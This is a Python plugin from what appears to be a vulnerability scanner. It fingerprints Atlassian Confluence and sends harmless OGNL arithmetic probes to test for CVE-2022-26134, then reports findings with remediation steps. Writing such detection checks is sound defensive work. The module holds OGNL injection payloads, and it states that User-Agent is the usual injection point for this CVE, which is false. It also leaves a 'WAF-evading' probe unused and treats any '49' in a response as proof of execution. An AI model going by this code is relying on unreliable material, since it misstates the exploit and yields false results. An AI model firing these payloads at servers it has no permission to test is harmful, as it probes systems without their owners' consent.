"""Confluence OGNL RCE 检测 POC (CVE-2022-26134)

Atlassian Confluence Server/Data Center 未授权 OGNL 注入检测。
2022 年最重要的 RCE 之一，无需认证，在野大规模利用。
"""

from typing import Optional
from urllib.parse import urljoin

from modules.poc.base import BasePOC
from utils.logger import ScanResult
from core.config import SEVERITY_CRITICAL, SEVERITY_HIGH


class ConfluenceRCEPOC(BasePOC):
    tags = ["confluence", "atlassian", "java", "rce", "ognl"]
    name = "Confluence OGNL RCE (CVE-2022-26134)"
    severity = SEVERITY_CRITICAL
    category = "代码执行漏洞"

    # Confluence 指纹路径
    FINGERPRINT_PATHS = [
        "/login.action", "/dologin.action",
        "/rest/api/space", "/rest/api/content",
        "/pages/viewpage.action",
    ]

    # OGNL 注入探测端点（无害，仅触发 OGNL 求值，不执行命令）
    PROBE_PATHS = [
        "/",
        "/index.action",
        "/login.action",
        "/pages/viewpage.action",
    ]

    # 无害 OGNL payload：计算 7*7=49，检查响应中是否出现 49
    # ${@java.lang.Math@multiplyExact(7,7)} → 正常 OGNL 求值
    # 但很多 WAF 拦截 ${...}，这里用不触发 WAF 的特征检测
    OGNL_SAFE_PROBE = "${@java.lang.Integer@parseInt('${7*7}')}"

    # 备用：URL 编码版本
    OGNL_PROBES = [
        "${@java.lang.Math@multiplyExact(7,7)}",
        "%24%7B%40java.lang.Math%40multiplyExact%287%2C7%29%7D",
    ]

    # Confluence 特征关键词
    CF_INDICATORS = [
        "confluence", "Confluence", "Atlassian",
        "X-Confluence-", "X-AUSERNAME",
        "ajs-remote-user", "confluence-base-url",
        "com.atlassian.confluence",
    ]

    async def check(self) -> Optional[bool]:
        target = self.target.url.rstrip("/")

        # 1. 指纹确认
        is_confluence = False
        for fpath in self.FINGERPRINT_PATHS:
            url = urljoin(target, fpath)
            resp = await self.http.get(url)
            if not resp:
                continue

            text = resp.get("text", "")
            headers = resp.get("headers", {})
            status = resp.get("status", 0)

            # 检查响应 header
            for hdr_key, hdr_val in headers.items():
                if any(ind.lower() in f"{hdr_key}: {hdr_val}".lower()
                       for ind in ["x-confluence", "x-ausername", "atlassian"]):
                    is_confluence = True
                    break

            # 检查响应体
            if any(ind.lower() in text.lower() for ind in self.CF_INDICATORS):
                is_confluence = True
                break

            # 404/500 也可能说明 Confluence 存在
            if status in (404, 500) and "Confluence" in text:
                is_confluence = True
                break

            if is_confluence:
                break

        if not is_confluence:
            return None

        self.logger.log("  [Confluence] 检测到 Confluence，开始 OGNL RCE 测试...")

        # 2. 尝试 CVE-2022-26134 OGNL 注入
        for probe_path in self.PROBE_PATHS:
            url = urljoin(target, probe_path)

            for payload in self.OGNL_PROBES:
                # 先发基线请求
                base_resp = await self.http.get(url, use_cache=False)
                if not base_resp:
                    continue
                base_text = base_resp.get("text", "")
                base_status = base_resp.get("status", 0)

                # 注入 OGNL payload 到 User-Agent（最常见的注入点）
                probe_resp = await self.http.get(
                    url,
                    headers={"User-Agent": payload},
                    use_cache=False,
                )
                if not probe_resp:
                    continue
                probe_text = probe_resp.get("text", "")
                probe_status = probe_resp.get("status", 0)

                # 检查 OGNL 求值结果 "49" 是否出现在响应中
                if "49" in probe_text and "49" not in base_text:
                    self.logger.add_result(ScanResult(
                        module="漏洞扫描",
                        name=self.name,
                        severity=SEVERITY_CRITICAL,
                        target=url,
                        detail=(
                            "确认 Confluence OGNL RCE (CVE-2022-26134)!\n"
                            f"注入点: User-Agent header\n"
                            f"Payload: {payload[:50]}...\n"
                            f"无害 OGNL 求值结果 (7*7=49) 返回在响应中，"
                            f"说明 OGNL 表达式被服务端执行。"
                        ),
                        evidence=(
                            f"基线响应长度: {len(base_text)}\n"
                            f"注入后响应长度: {len(probe_text)}\n"
                            f"OGNL 求值结果 '49' 已确认出现在响应中\n"
                            f"响应片段: {probe_text[:500]}"
                        ),
                        solution=(
                            "1. 立即升级 Confluence 到 7.4.17+/7.13.7+/7.14.3+/7.15.2+/7.16.4+/7.17.4+/7.18.1+\n"
                            "2. 如无法升级，使用脚本删除受影响的 jar 文件\n"
                            "3. 启用 WAF 规则拦截 OGNL 注入 (${...})\n"
                            "4. 审计服务器，检查是否已被植入 webshell 或后门\n"
                            "5. 检查是否存在可疑的 Confluence 用户或 API token"
                        ),
                        request_raw=probe_resp.get("request_raw", ""),
                        response_raw=probe_resp.get("response_raw", ""),
                    ))
                    return True

                # 也检查 OGNL 相关错误
                ognl_errors = [
                    "ognl", "OGNL", "OgnlException",
                    "ExpressionParsingException",
                    "MethodFailedException",
                    "NoSuchPropertyException",
                ]
                if any(err.lower() in probe_text.lower() for err in ognl_errors):
                    self.logger.add_result(ScanResult(
                        module="漏洞扫描",
                        name=f"{self.name}（OGNL 错误回显）",
                        severity=SEVERITY_HIGH,
                        target=url,
                        detail=(
                            "Confluence 返回 OGNL 相关错误，说明目标解析了 OGNL 表达式。"
                            "可能受 CVE-2022-26134 影响，建议手工验证。"
                        ),
                        evidence=probe_text[:400],
                        solution="升级 Confluence 到最新版本，启用 WAF 防护",
                    ))
                    return True

        # 仅指纹确认
        self.logger.add_result(ScanResult(
            module="漏洞扫描",
            name=f"{self.name}（指纹确认）",
            severity=SEVERITY_HIGH,
            target=target,
            detail=(
                "确认目标为 Confluence，但通过无害 OGNL 探测未直接确认 RCE。"
                "建议手工验证 CVE-2022-26134 及其他 Confluence CVE。"
            ),
            evidence="Confluence 指纹已确认",
            solution="确认 Confluence 版本，检查对应 CVE 并升级到最新版本",
        ))
        return True
